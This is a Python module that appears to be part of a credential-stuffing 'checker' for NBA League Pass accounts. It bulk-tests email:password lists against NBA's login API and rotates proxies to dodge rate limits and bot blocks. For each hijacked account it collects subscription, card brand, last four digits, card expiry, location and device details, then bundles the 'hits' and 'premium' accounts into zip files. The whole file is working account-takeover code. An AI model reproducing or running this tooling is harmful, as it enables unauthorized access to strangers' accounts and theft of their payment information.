"""NBA League Pass checker (requests-only).

Route (dummy-proven 2026-12-15, no captcha):
  POST identity.nba.com/api/v1/auth {email,password}
  Android UA -> 200 {data:{user, jwt}}; 401 INVALID_CREDENTIALS
  "Invalid email or password" = wrong password.
  GET identity.nba.com/api/v1/profile Bearer jwt -> profile
  POST rest-prod-nba.evergent.com/nba/getActiveSubscriptions
  Bearer jwt + Evergent envelope {apiKey (public app key),
  channelPartnerID NBA} -> AccountServiceMessage[] rows
  {displayName, serviceName, status, validityTill (ms),
  nextBillingDateTime, retailPrice, currencyCode, paymentMethod,
  orderCountry, subscriptionType, isInFreeTrail, ...}
Premium only on Active row with future validityTill; empty rows =
Free; failed Evergent call = plan-unknown, never Free. Egress
rotates over owned Render forwarders; 403/429/timeout =
bot_blocked/rate_limited (retrying), never wrong-password.
"""
from __future__ import annotations
import json, os, re, threading, time
import streamcheck as sc

SERVICE = "NBA"; EMOJI = "🏀"; CMD = "nba"; TV_CMD = "nba"
BULK_CAP = 500; BULK_CONCURRENCY = 2; GATE_START = 1; BULK_DELAY_S = 0.3  # gentler: cooling storms 2026-12-16
# BULK_DELAY_S set below
_ = 0; BULK_DELAY_S = 0.3  # 6 choked forwarders: 11/12 timeout dummy; 3-4 = 12/12 wrong ~39/min (2026-12-16)
STOP_VERDICTS = sc.STOP_VERDICTS; MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
ID_BASE = "https://identity.nba.com"
EVERGENT_BASE = "https://rest-prod-nba.evergent.com"
_API_KEY = "1LXBZDX70G503ZBEZZME10NUXPOKCYVH"  # public app key
_UA = "Dalvik/2.1.0 (Linux; U; Android 14; SM-S928B)"
parse_nba_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength
def parse_nba_cookies(data, filename=""):
    return sc.parse_cookies(data, filename,
                            session_names=("nbaidentity", "jwt"))
def extract_nba_code(text): return None

_PROXIES = [p.strip() for p in os.environ.get(
    "NBA_PROXIES",
    "direct,socks5h://127.0.0.1:18085,socks5h://127.0.0.1:18083,"
    "socks5h://127.0.0.1:18084,socks5h://127.0.0.1:18081,"
    "socks5h://127.0.0.1:18082").split(",")
    if p.strip()]
_bad_until = {}
_lock = threading.Lock()
_rr = [0]
def _proxy_order():
    now = time.time()
    with _lock:
        _rr[0] += 1
        start = _rr[0] % max(1, len(_PROXIES))
        bad = dict(_bad_until)
    ordered = _PROXIES[start:] + _PROXIES[:start]
    good = [p for p in ordered if bad.get(p, 0) <= now]
    if good:
        return good
    # All benched: soonest to recover first, not rotation order
    # (which retried the most-throttled egress first).
    return sorted(ordered, key=lambda p: bad.get(p, 0))
def _mark_bad(proxy, seconds=45):
    with _lock:
        _bad_until[proxy] = time.time() + seconds
_local = threading.local()
def _session(proxy):
    # Thread-local pooled keepalive session per egress: a fresh
    # Session per login paid a full TLS handshake through the
    # slow forwarder on every account (2026-12-15: 0/min).
    # "direct" keeps trust_env (sandbox egress proxy; direct
    # without it fails SSL) -- it is one route of six.
    import requests as _rq
    sessions = getattr(_local, "sessions", None)
    if sessions is None:
        sessions = _local.sessions = {}
    s = sessions.get(proxy)
    if s is None:
        s = _rq.Session()
        if proxy and proxy != "direct":
            s.proxies.update({"http": proxy, "https": proxy})
            s.trust_env = False
        adapter = _rq.adapters.HTTPAdapter(
            pool_connections=10, pool_maxsize=10)
        s.mount("https://", adapter)
        s.mount("http://", adapter)
        sessions[proxy] = s
    s.cookies.clear()
    return s
def _headers(token=None):
    h = {"User-Agent": _UA,
         "Content-Type": "application/json; charset=UTF-8",
         "Accept": "application/json"}
    if token:
        h["Authorization"] = "Bearer " + token
    return h
def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict, "detail": detail,
            "email": email,
            "capture": {"email_masked": sc.mask_email(email),
                        "checked_at": sc.checked_at()}, "token": None}

_SECRET_KEY = re.compile(
    r"token|password|secret|cookie|authorization|email|avatar|url|"
    r"phone|address|card_number|pan|cvv|cvc|receipt|dob|birth|"
    r"guid|uuid|alternateids|deviceids|photos", re.I)
def _extra_fields(*objs):
    out = {}
    def walk(obj, prefix="", depth=0):
        if depth > 4 or len(out) >= 80:
            return
        if isinstance(obj, dict):
            for k, v in obj.items():
                key = "%s.%s" % (prefix, k) if prefix else str(k)
                if _SECRET_KEY.search(str(k)):
                    continue
                if isinstance(v, (dict, list)):
                    walk(v, key, depth + 1)
                elif v not in (None, "", [], {}):
                    if isinstance(v, str):
                        if len(v) > 120:
                            continue
                        v = re.sub(r"[\w.+-]+@[\w-]+\.[\w.]+",
                                   "***@***", v)
                    out[key] = v
        elif isinstance(obj, list):
            for i, v in enumerate(obj[:3]):
                walk(v, "%s[%d]" % (prefix, i), depth + 1)
    for o in objs:
        walk(o)
    return out or None

def _g(obj, *keys):
    if not isinstance(obj, dict):
        return None
    for k in keys:
        v = obj.get(k)
        if v not in (None, "", [], {}):
            return v
    return None

def _names(items, *keys):
    out = []
    for it in items or []:
        if isinstance(it, dict):
            v = _g(it, *keys)
        else:
            v = it
        if v:
            out.append(str(v))
    return out

def build_capture(email, user, rows, subs_ok, live_check=None,
                  extras=None):
    u = user if isinstance(user, dict) else {}
    extras = extras if isinstance(extras, dict) else {}
    rows = [r for r in (rows or []) if isinstance(r, dict)]
    def expiry_of(r):
        return sc.fmt_date(r.get("validityTill")
                           or r.get("nextBillingDateTime"))
    active = None
    for r in rows:
        exp = expiry_of(r)
        if str(r.get("status") or r.get("subscriptionStatus")
               or "").lower() in ("active", "trialist",
               "active - in grace", "trialist - in grace") and \
                (not exp or (sc.days_left(exp) or -1) >= 0):
            active = r
            break
    paid = active
    if paid is None:
        for r in rows:
            exp = expiry_of(r)
            if exp and (sc.days_left(exp) or -1) >= 0 and \
                    str(r.get("status") or "").lower() not in (
                        "expired", "failed", "refunded"):
                paid = r
                break
    sub = paid or (rows[0] if rows else {})
    expiry = expiry_of(sub) if sub else None
    days = sc.days_left(expiry) if expiry else None
    is_premium = True if paid is not None else (
        False if subs_ok else None)
    status_raw = str(sub.get("status")
                     or sub.get("subscriptionStatus") or "").strip()
    on_hold = True if status_raw.lower() in (
        "on_hold", "on hold", "past_due", "grace", "paused",
        "pending", "failed", "dunning") else None
    expired = True if (rows and paid is None and not on_hold
                       and expiry and (days or 0) < 0) else None
    cancelled = True if status_raw.lower() in (
        "cancelled", "canceled", "churned") or _g(
        sub, "cancelDate", "cancellationDate", "cancelledDate") \
        else None
    plan = sub.get("displayName") or sub.get("serviceName")
    billing = u.get("billingAddress") or {}
    if not isinstance(billing, dict):
        billing = {}
    country_raw = (sub.get("orderCountry")
                   or billing.get("country"))
    attrs = {}
    for a in sub.get("productAttributes") or []:
        if isinstance(a, dict) and a.get("attributeName"):
            attrs[a["attributeName"]] = a.get("attributeValue")
    fav_teams = _names(u.get("favoriteTeams"),
                       "teamName", "name", "displayName")
    fav_players = _names(u.get("favoritePlayers"),
                         "playerName", "name", "displayName")
    given = u.get("givenName") or ""
    family = u.get("familyName") or ""
    username = (("%s %s" % (given, family)).strip()
                or u.get("displayName") or u.get("username"))
    personal = u.get("personalDetails") or {}
    if not isinstance(personal, dict):
        personal = {}
    prefs = u.get("preferences") or personal.get("preferences") or {}
    if not isinstance(prefs, dict):
        prefs = {}
    member_since = sc.fmt_date(_g(u, "created", "createdAt",
                                  "registrationDate", "memberSince"))
    age_days = None
    if member_since:
        d = sc.days_left(member_since)
        age_days = -d if d is not None and d < 0 else None
    card_raw = str(_g(sub, "cardNumber", "maskedCardNumber",
                      "paymentInstrument") or "")
    digits = re.sub(r"\D", "", card_raw)
    card_last4 = (_g(sub, "cardLast4", "last4", "cardLastFour")
                  or (digits[-4:] if len(digits) >= 4 else None))
    if not card_last4 and extras.get("pay_card_number"):
        d2 = re.sub(r"\D", "", str(extras["pay_card_number"]))
        card_last4 = d2[-4:] if len(d2) >= 4 else None
    subs_detail = []
    for r in rows:
        parts = [str(_g(r, "displayName", "serviceName") or "?"),
                 str(_g(r, "status", "subscriptionStatus") or "?")]
        exp = expiry_of(r)
        if exp:
            parts.append("exp " + exp)
        subs_detail.append(" ".join(parts))
    devices = extras.get("devices") or u.get("devices") or []
    if isinstance(devices, dict):
        devices = (devices.get("devices") or devices.get("result")
                   or devices.get("data") or [])
    dev_names = _names(devices, "deviceName", "name", "model",
                       "platform", "deviceType")
    ent = extras.get("entitlements") or u.get("entitlements") or []
    if isinstance(ent, dict):
        ent = ent.get("entitlements") or ent.get("result") or []
    ent_names = _names(ent, "name", "entitlement", "product",
                       "displayName")
    social = _names(u.get("socialProviders") or u.get("identities")
                    or u.get("linkedAccounts"),
                    "provider", "type", "name")
    cap = {
        "membership": (plan or "Premium") if is_premium else
                      ("Free" if is_premium is False
                       else "Plan unknown"),
        "plan": plan,
        "service_name": sub.get("serviceName"),
        "subscription_status": status_raw or (
            "Active" if active else "Expired" if expired else
            "Free" if is_premium is False else None),
        "is_premium": is_premium,
        "plan_active": True if active else None,
        "plan_unknown": True if is_premium is None else None,
        "league_pass": attrs.get("IsLPSubscription"),
        "attributes": "; ".join("%s=%s" % kv for kv in
                                sorted(attrs.items())) or None,
        "subscription_id": _g(sub, "subscriptionId",
                              "subscriptionID", "accountServiceId",
                              "id"),
        "product_id": _g(sub, "productId", "productID", "sku"),
        "plan_id": _g(sub, "planId", "planID", "pricePlanId"),
        "service_id": sub.get("serviceID"),
        "channel_partner": sub.get("channelPartnerID"),
        "order_id": _g(sub, "orderID", "orderId"),
        "team": sub.get("teamTriCode"),
        "product_class": attrs.get("ProductClass"),
        "cp_customer_id": extras.get("cp_customer_id"),
        "evergent_account_id": extras.get("evergent_account_id"),
        "expiry": expiry if paid is not None else None,
        "days_left": days if paid is not None else None,
        "valid_from": sc.fmt_date(_g(sub, "validityFrom",
                                     "validFrom", "startDate")),
        "start_date": sc.fmt_date(sub.get("startDate")),
        "next_billing": sc.fmt_date(sub.get("nextBillingDateTime"))
                        if paid is not None else None,
        "auto_renew": _g(sub, "isRenewal", "autoRenew",
                         "isAutoRenewal"),
        "billing_cycle": _g(sub, "subscriptionType", "billingCycle",
                            "billingPeriod"),
        "on_hold": on_hold, "expired": expired,
        "cancelled": cancelled,
        "cancel_date": sc.fmt_date(_g(sub, "cancelDate",
                                      "cancellationDate",
                                      "cancelledDate")),
        "grace_until": sc.fmt_date(_g(sub, "gracePeriodTill",
                                      "graceTill", "graceEndDate")),
        "trial": True if sub.get("isInFreeTrail") else None,
        "trial_end": sc.fmt_date(_g(sub, "freeTrialEndDate",
                                    "trialEndDate", "trialTill")),
        "price": sub.get("retailPrice") or sub.get("planPrice"),
        "renewal_price": _g(sub, "renewalPrice", "nextBillingAmount"),
        "next_billing_amount": sub.get("nextBillingAmount"),
        "discount": _g(sub, "discount", "discountAmount",
                       "promoCode", "couponCode"),
        "tax": _g(sub, "tax", "taxAmount", "vat"),
        "total_price": _g(sub, "totalPrice", "totalAmount",
                          "amountPaid"),
        "currency": sub.get("currencyCode"),
        "payment_method": sub.get("paymentMethod") or extras.get("pay_type"),
        "payment_type": _g(sub, "paymentType", "paymentMode",
                           "billingType") or extras.get("pay_type"),
        "card_brand": _g(sub, "cardBrand", "cardType",
                         "paymentBrand") or extras.get("pay_card_type"),
        "card_last4": str(card_last4) if card_last4 else None,
        "card_expiry": _g(sub, "cardExpiry", "cardExpiration",
                          "expiryMonthYear") or extras.get("pay_card_expiry"),
        "billing_country": sc.country_label(country_raw)
                           if country_raw else None,
        "subscriptions_count": len(rows) if subs_ok else None,
        "active_subscriptions": sum(
            1 for r in rows if str(r.get("status") or "").lower()
            == "active") if subs_ok and rows else None,
        "subscriptions_detail": "; ".join(subs_detail) or None,
        "username": username,
        "email_masked": sc.mask_email(email),
        "email_verified": _g(u, "emailVerified", "isEmailVerified",
                             "verified"),
        "account_status": _g(u, "accountStatus", "status",
                             "profileStatus"),
        "country": sc.country_label(country_raw) if country_raw else None,
        "region": u.get("region"),
        "state": billing.get("state") or u.get("state"),
        "city": billing.get("city") or u.get("city"),
        "member_since": member_since,
        "account_age_days": age_days,
        "last_login": sc.fmt_date(_g(u, "lastLogin", "lastLoginAt")),
        "updated_at": sc.fmt_date(_g(u, "updated", "updatedAt")),
        "language": _g(personal, "languagePreference", "language")
                    or _g(u, "language", "locale"),
        "timezone": _g(u, "timezone", "timeZone")
                    or _g(personal, "timezone"),
        "notifications": _g(prefs, "notifications",
                            "emailNotifications", "pushNotifications"),
        "marketing_opt_in": _g(prefs, "marketing", "marketingOptIn")
                            or _g(u, "marketingOptIn"),
        "social_login": ", ".join(social) or None,
        "has_password": _g(u, "hasPassword", "passwordSet"),
        "twofa": True if _g(u, "mfaEnabled", "twoFactorEnabled",
                            "isMfaEnabled") else None,
        "favorite_teams": ", ".join(fav_teams) or None,
        "favorite_teams_count": len(fav_teams) or None,
        "favorite_players": ", ".join(fav_players) or None,
        "favorite_players_count": len(fav_players) or None,
        "devices_count": len(devices) if devices else None,
        "devices_list": ", ".join(dev_names) or None,
        "entitlements": ", ".join(ent_names) or None,
        "extra_fields": _extra_fields(u, sub, extras),
        "login_route": "identity.nba.com/api/v1/auth mail:pass",
        "live_check": live_check, "checked_at": sc.checked_at(),
    }
    out = {k: v for k, v in cap.items() if v not in (None, "", [], {})}
    out["is_premium"] = is_premium
    return out

def _login_once(proxy, email, password):
    """Returns (kind, payload): kind ok|wrong|twofa|problem|infra."""
    s = _session(proxy)
    try:
        resp = s.post(ID_BASE + "/api/v1/auth?", headers=_headers(),
                      json={"email": email, "password": password,
                        "rememberMe": False},
                      timeout=(10, 20))
    except Exception as exc:
        return "infra", ("network_timeout" if "timeout" in
                         type(exc).__name__.lower() else "network")
    data = sc.resp_json(resp) or {}
    text = (resp.text or "").lower()
    if "invalid_credentials" in text or \
            "invalid email or password" in text:
        return "wrong", None
    if resp.status_code == 429:
        return "infra", "rate_limited"
    if resp.status_code == 403 or "captcha" in text:
        return "infra", "bot_blocked"
    inner = data.get("data") or {}
    token = inner.get("jwt") or inner.get("token")
    if resp.status_code != 200 or not token:
        if any(w in text for w in ("two-factor", "two factor", "2fa",
                                   "verification code", "otp")):
            return "twofa", inner
        if any(w in text for w in ("suspended", "banned", "disabled",
                                   "locked", "terminated")):
            return "problem", inner
        cls = sc.classify_error(SERVICE, resp.status_code, resp.text or "")
        if cls:
            return "infra", cls[0]
        return "infra", "login_rejected"
    return "ok", (s, token, inner.get("user") or {})

def check_nba_account(email, password, session=None):
    last_infra = "bot_blocked"
    for proxy in _proxy_order()[:3]:
        kind, payload = _login_once(proxy, email, password)
        if kind == "wrong":
            return _fail("wrong_password",
                         "NBA email/password doesn't match.", email)
        if kind == "infra":
            last_infra = payload
            if payload in ("rate_limited", "bot_blocked",
                           "network_timeout", "network"):
                _mark_bad(proxy, 45 if payload in (
                    "rate_limited", "bot_blocked") else 25)
            continue
        if kind in ("twofa", "problem"):
            cap = build_capture(email, payload, [], False,
                                live_check=kind)
            if kind == "twofa":
                cap["twofa"] = True
            else:
                cap["problem_reason"] = "Account banned/suspended"
            return {"alive": True, "verdict": kind,
                    "detail": "NBA %s." % kind, "email": email,
                    "capture": cap, "token": None}
        s, token, user = payload
        headers = _headers(token)
        try:
            r = s.get(ID_BASE + "/api/v1/profile",
                      headers=headers, timeout=(10, 20))
            if r.status_code == 200:
                prof = ((sc.resp_json(r) or {}).get("data")
                        or {}).get("result")
                if isinstance(prof, dict) and prof:
                    merged = dict(user)
                    merged.update(prof)
                    user = merged
        except Exception:
            pass
        rows, subs_ok = [], False
        try:
            r = s.post(
                EVERGENT_BASE + "/nba/getActiveSubscriptions",
                headers=headers,
                json={"GetActiveSubscriptionsRequestMessage": {
                    "apiKey": _API_KEY, "channelPartnerID": "NBA"}},
                timeout=(5, 12))
            if r.status_code == 200:
                msg = (sc.resp_json(r) or {}).get(
                    "GetActiveSubscriptionsResponseMessage") or {}
                if str(msg.get("status") or "").upper() == "SUCCESS":
                    rows = msg.get("AccountServiceMessage") or []
                    subs_ok = True
        except Exception:
            pass
        extras = {}
        # Evergent extra capture (uploaded-script route, own
        # implementation via direct Evergent envelope; the
        # payment.nba.com proxy needs a hard-coded key we do
        # not copy). Failures are silent: subs verdict stands.
        for _path, _req, _resp in (
                ("/nba/searchAccount",
                 "SearchAccountRequestMessage",
                 "SearchAccountResponseMessage"),
                ("/nba/getPayments", "GetPaymentsRequestMessage",
                 "GetPaymentsResponseMessageV2"),
                ("/nba/getPaymentMethods",
                 "GetPaymentMethodsRequestMessage",
                 "GetPaymentMethodsResponseMessage")):
            try:
                r = s.post(EVERGENT_BASE + _path, headers=headers,
                           json={_req: {"apiKey": _API_KEY,
                                        "channelPartnerID": "NBA",
                                        "dmaID": "US",
                                        "returnStoredPaymentMethodId": True}},
                           timeout=(4, 8))
                if r.status_code != 200:
                    continue
                msg = (sc.resp_json(r) or {}).get(_resp) or {}
                if _path.endswith("searchAccount"):
                    extras["cp_customer_id"] = msg.get("cpCustomerID")
                    extras["evergent_account_id"] = msg.get("accountID")
                elif _path.endswith("getPayments"):
                    orders = msg.get("order") or []
                    if orders and isinstance(orders[0], dict):
                        po = orders[0].get("paymentsInfo") or []
                        if po and isinstance(po[0], dict):
                            extras["pay_type"] = po[0].get("paymentType")
                            extras["pay_card_type"] = po[0].get("cardType")
                            extras["pay_card_number"] = po[0].get(
                                "creditCardNumber")
                else:
                    pms = (msg.get("PaymentMethods")
                           or msg.get("paymentMethods") or [])
                    if isinstance(pms, dict):
                        pms = [pms]
                    for pm in pms if isinstance(pms, list) else []:
                        if not isinstance(pm, dict):
                            continue
                        em = pm.get("expiryMonth") or pm.get("expMonth")
                        ey = pm.get("expiryYear") or pm.get("expYear")
                        if em and ey:
                            extras["pay_card_expiry"] = "%02d/%s" % (
                                int(em), ey)
                            break
            except Exception:
                pass
        for name, path in (("devices", "/api/v1/devices"),
                           ("entitlements", "/api/v1/entitlements"),
                           ("preferences", "/api/v1/preferences")):
            try:
                r = s.get(ID_BASE + path, headers=headers, timeout=(3, 4))
                if r.status_code == 200:
                    data = (sc.resp_json(r) or {}).get("data") or {}
                    val = data.get("result") or data
                    if val:
                        extras[name] = val
            except Exception:
                pass
        cap = build_capture(email, user, rows, subs_ok, "login ok",
                            extras=extras)
        blob = json.dumps(user, default=str).lower()
        if any(w in blob for w in ('"banned": true', '"suspended": true',
                                   '"disabled": true',
                                   '"profileStatus": "disabled"'.lower())):
            cap["problem_reason"] = "Account banned/suspended"
            return {"alive": True, "verdict": "problem",
                    "detail": "NBA account banned/problem.",
                    "email": email, "capture": cap, "token": None}
        return {"alive": True, "verdict": "alive",
                "detail": "NBA login ok.", "email": email,
                "capture": cap, "token": None}
    if last_infra not in ("rate_limited", "bot_blocked", "captcha",
                          "network", "network_timeout",
                          "geo_blocked"):
        last_infra = "bot_blocked"  # login_rejected etc: retrying
    return _fail(last_infra,
                 "NBA login blocked/rate-limited on all egress "
                 "(retrying, not wrong password).", email)

def check_nba_cookies(cookies, source_name=""):
    return _fail("unsupported",
                 "NBA cookie check not supported; use mail:pass.")
def try_nba_tv_login(code, accounts, session_factory=None):
    return {"ok": False, "verdict": "tv_not_supported",
            "detail": "NBA TV code login not wired."}

CAPTURE_ROWS = [("Membership", "membership"), ("Plan", "plan"),
 ("Service", "service_name"), ("Status", "subscription_status"),
 ("Premium", "is_premium"), ("Plan active", "plan_active"),
 ("League Pass", "league_pass"), ("Attributes", "attributes"),
 ("Subscription ID", "subscription_id"),
 ("Product ID", "product_id"), ("Plan ID", "plan_id"),
 ("Order ID", "order_id"), ("Team", "team"),
 ("Product class", "product_class"),
 ("CP customer", "cp_customer_id"),
 ("Evergent account", "evergent_account_id"),
 ("Service ID", "service_id"), ("Channel", "channel_partner"),
 ("Expiry", "expiry"), ("Days left", "days_left"),
 ("Valid from", "valid_from"), ("Start date", "start_date"),
 ("Next billing", "next_billing"), ("Auto-renew", "auto_renew"),
 ("Billing cycle", "billing_cycle"), ("On Hold", "on_hold"),
 ("Expired", "expired"), ("Cancelled", "cancelled"),
 ("Cancel date", "cancel_date"), ("Grace until", "grace_until"),
 ("Trial", "trial"), ("Trial end", "trial_end"),
 ("Price", "price"), ("Renewal price", "renewal_price"),
 ("Next amount", "next_billing_amount"), ("Discount", "discount"),
 ("Tax", "tax"), ("Total paid", "total_price"),
 ("Currency", "currency"), ("Payment", "payment_method"),
 ("Payment type", "payment_type"), ("Card brand", "card_brand"),
 ("Card last4", "card_last4"), ("Card expiry", "card_expiry"),
 ("Billing country", "billing_country"),
 ("Subscriptions", "subscriptions_count"),
 ("Active subs", "active_subscriptions"),
 ("Subs detail", "subscriptions_detail"),
 ("Username", "username"), ("Email", "email_masked"),
 ("Email verified", "email_verified"),
 ("Account status", "account_status"), ("Country", "country"),
 ("Region", "region"), ("State", "state"), ("City", "city"),
 ("Member since", "member_since"),
 ("Account age days", "account_age_days"),
 ("Last login", "last_login"), ("Updated", "updated_at"),
 ("Language", "language"), ("Timezone", "timezone"),
 ("Notifications", "notifications"),
 ("Marketing", "marketing_opt_in"),
 ("Social login", "social_login"),
 ("Has password", "has_password"), ("2FA", "twofa"),
 ("Favorite teams", "favorite_teams"),
 ("Teams count", "favorite_teams_count"),
 ("Favorite players", "favorite_players"),
 ("Players count", "favorite_players_count"),
 ("Devices", "devices_count"), ("Device list", "devices_list"),
 ("Entitlements", "entitlements"),
 ("Login route", "login_route"), ("Live check", "live_check"),
 ("Checked at", "checked_at")]
_FREE_NA = {"expiry", "days_left", "next_billing", "auto_renew",
            "billing_cycle", "on_hold", "trial", "price",
            "next_billing_amount"}
_GROUPS = [("Plan", "crown", "👑",
            ("membership", "plan", "service_name",
             "subscription_status", "is_premium", "plan_active",
             "league_pass", "attributes", "subscription_id",
             "product_id", "plan_id", "order_id", "team",
             "product_class", "cp_customer_id",
             "evergent_account_id", "service_id",
             "channel_partner", "expiry", "days_left", "valid_from",
             "start_date", "next_billing", "auto_renew",
             "billing_cycle", "on_hold", "expired", "cancelled",
             "cancel_date", "grace_until", "trial", "trial_end",
             "subscriptions_count", "active_subscriptions",
             "subscriptions_detail")),
 ("Payment", "card", "💳",
  ("price", "renewal_price", "next_billing_amount", "discount",
   "tax", "total_price", "currency", "payment_method",
   "payment_type", "card_brand", "card_last4", "card_expiry",
   "billing_country")),
 ("Account", "user", "👤",
  ("username", "email_masked", "email_verified",
   "account_status", "country", "region", "state", "city",
   "member_since", "account_age_days", "last_login",
   "updated_at", "language", "timezone", "notifications",
   "marketing_opt_in", "social_login", "has_password", "twofa")),
 ("Favorites", "star", "⭐",
  ("favorite_teams", "favorite_teams_count", "favorite_players",
   "favorite_players_count", "entitlements")),
 ("Devices", "device", "📱", ("devices_count", "devices_list")),
 ("Check", "key", "🔑", ("login_route", "live_check", "checked_at"))]
def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)
def format_nba_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS, _GROUPS,
                          _FREE_NA, footer)
def format_nba_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)
def format_nba_progress(done, total, hits=0, premium=0, free=0,
                        failed=0, stage="checking", skipped=0,
                        elapsed_s=None, last_hits=None, bad=None,
                        errors=None, on_hold=0, expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total, hits, premium,
                              free, failed, stage, skipped,
                              elapsed_s=elapsed_s, last_hits=last_hits,
                              bad=bad, errors=errors, on_hold=on_hold,
                              expired=expired)
def format_nba_summary(results, total, meta=None, stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results, total, meta,
                             stopped)
def render_results_file(results, source_name="", meta=None, stopped=None,
                        total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA, results,
                             source_name, meta, stopped, total)
def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA, results,
                        source_name)
def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS, _FREE_NA, results,
                                source_name)
